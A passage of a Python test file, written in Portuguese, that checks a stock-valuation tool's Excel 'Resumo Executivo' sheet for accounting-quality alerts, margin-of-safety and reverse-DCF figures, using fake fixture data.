        "alertas_qualidade": [
            {"tipo": "capex_estrutural_alto", "severidade": "alerta",
             "mensagem": "CAPEX/receita subiu em todos os exercícios disponíveis (teste)."},
        ],
    }
    base.update(sobrescritas)
    return base


def _reverse_dcf_fake(**sobrescritas):
    base = {
        "preco_mercado_usado": 42.0,
        "crescimento_terminal_implicito_motor_agregado": {"disponivel": True, "g_terminal_implicito": 0.045},
        "margem_ebit_implicita_motor_operacional": {
            "disponivel": True, "margem_ebit_implicita_vetor": [0.251] * 5,
        },
    }
    base.update(sobrescritas)
    return base


def _textos_resumo(ws, max_linhas=80) -> str:
    return " ".join(
        str(ws.cell(row=r, column=c).value or "") for r in range(1, max_linhas) for c in (1, 2)
    )


def test_resumo_mostra_alertas_qualidade_com_aviso_explicito_de_nao_recomendacao(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = _dcf_operacional_fake()
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "Alertas de qualidade contábil" in textos
    assert "NUNCA uma recomendação de compra ou venda" in textos
    assert "CAPEX/receita subiu em todos os exercícios" in textos


def test_resumo_sem_alertas_qualidade_mostra_mensagem_explicita(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = _dcf_operacional_fake(alertas_qualidade=[])
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "Nenhum red flag disparado" in textos


def test_resumo_mostra_margem_de_seguranca_distinta_do_potencial(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = _dcf_operacional_fake()
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    linha = next(
        r for r in range(1, 80) if str(ws.cell(row=r, column=1).value or "") == "Margem de segurança (%)"
    )
    assert ws.cell(row=linha, column=2).value == pytest.approx(-327.8)
    comentario = ws.cell(row=linha, column=2).comment
    assert comentario is not None
    assert "NUNCA confundir" in comentario.text
    assert "Potencial (modelo, %)" in comentario.text


def test_resumo_dcf_operacional_indisponivel_mostra_motivo_real(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = {
        "disponivel": False,
        "motivo": "não se aplica a instituições financeiras/seguradoras (teste).",
        "alertas_qualidade": [],
    }
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "não se aplica a instituições financeiras" in textos
    assert "Margem de segurança (%)" not in textos  # sem DCF disponível, nunca inventa a métrica


def test_resumo_mostra_premissa_implicita_de_mercado_reverse_dcf(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = _dcf_operacional_fake()
    consolidado["reverse_dcf"] = _reverse_dcf_fake()
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "Premissas implícitas de mercado (Reverse DCF)" in textos
    linha_cresc = next(
        r for r in range(1, 80)
        if "Crescimento implícito" in str(ws.cell(row=r, column=1).value or "")
    )
    assert ws.cell(row=linha_cresc, column=2).value == pytest.approx(0.045)
    linha_margem = next(
        r for r in range(1, 80)
        if "Margem EBIT implícita" in str(ws.cell(row=r, column=1).value or "")
    )
    assert ws.cell(row=linha_margem, column=2).value == pytest.approx(0.251)


def test_resumo_reverse_dcf_sem_solucao_mostra_motivo_nunca_numero_inventado(_mocks_rede):
    consolidado = _consolidado_fake()
    consolidado["dcf_operacional"] = _dcf_operacional_fake()
    consolidado["reverse_dcf"] = _reverse_dcf_fake(
        crescimento_terminal_implicito_motor_agregado={
            "disponivel": False, "motivo": "preço de mercado exigiria g_terminal acima do WACC (teste).",
        },
        margem_ebit_implicita_motor_operacional={
            "disponivel": False, "motivo": "patrimônio nunca fica positivo no intervalo testado (teste).",
        },
    )
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=consolidado)
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "g_terminal acima do WACC" in textos
    assert "patrimônio nunca fica positivo" in textos


def test_resumo_sem_dcf_operacional_e_reverse_dcf_mostra_nao_disponivel_sem_quebrar(_mocks_rede):
    """consolidado sem as chaves novas (análise antiga/ainda sem a
    integração) - degrada pra NAO_DISPONIVEL, nunca lança exceção."""
    dados = export_excel.gerar_workbook_ticker("TESTE3", consolidado=_consolidado_fake())
    wb = _carregar(dados, data_only=False)
    ws = wb["Resumo Executivo"]
    textos = _textos_resumo(ws)
    assert "Alertas de qualidade contábil" in textos
    assert "Premissas implícitas de mercado (Reverse DCF)" in textos
    assert export_excel.NAO_DISPONIVEL in textos
